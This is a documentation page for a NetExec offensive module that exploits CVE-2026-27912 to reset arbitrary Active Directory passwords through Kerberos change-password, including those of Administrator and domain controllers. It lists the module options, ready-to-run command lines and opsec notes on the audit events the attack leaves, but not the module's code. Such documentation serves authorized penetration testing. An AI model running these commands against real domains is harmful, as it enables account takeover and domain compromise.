# resetnightmare

`Low-priv` · protocols: `ldap` · category: Privilege Escalation

Exploit ResetNightmare (CVE-2026-27912) to reset any account's password via Kerberos change password

- **Phase:** `privilege-escalation`
- **Requires:** valid-cred
- **Produces:** config-change

## Opsec

Changes an account password; audit event 4723/4724 and Kerberos change-password traffic.

## Notes

Exploits the issue tracked as CVE-2026-27912 (Kerberos change-password handling) to reset a target account's password. Lab-test before use; only run against systems you are authorized to test.

## Module options

```text
Reset any account's password by abusing the Kerberos Change Password protocol (CVE-2026-27912, ResetNightmare).
Requires GenericWrite over a controlled account's userPrincipalName, and an unpatched DC.

TARGET          sAMAccountName of the account whose password gets reset (append $ for a computer)
NEW_PASSWORD    New password to set on TARGET
UPN_USER        sAMAccountName of a controlled account you can write a userPrincipalName to (not the login account)
UPN_PASSWORD    Cleartext password of UPN_USER
UPN_NTHASH      NT Hash of UPN_USER

Examples:
netexec ldap <ip> -u <username> -p <password> -M resetnightmare -o TARGET=Administrator NEW_PASSWORD='NewPass!' UPN_USER=controlled UPN_PASSWORD='Passw0rd!'
netexec ldap <ip> -u <username> -p <password> -M resetnightmare -o TARGET=Administrator NEW_PASSWORD='NewPass!' UPN_USER=controlled UPN_NTHASH='31d6cfe0d16ae931b73c59d7e0c089c0'
netexec ldap <ip> -u <username> -p <password> -M resetnightmare -o TARGET=DC01$ NEW_PASSWORD='NewPass!' UPN_USER=controlled$ UPN_PASSWORD='Passw0rd!'
```

## Example

```bash
nxc ldap <target> -u user -p pass -M resetnightmare
```

Source: `nxc/modules/resetnightmare.py` (139 lines)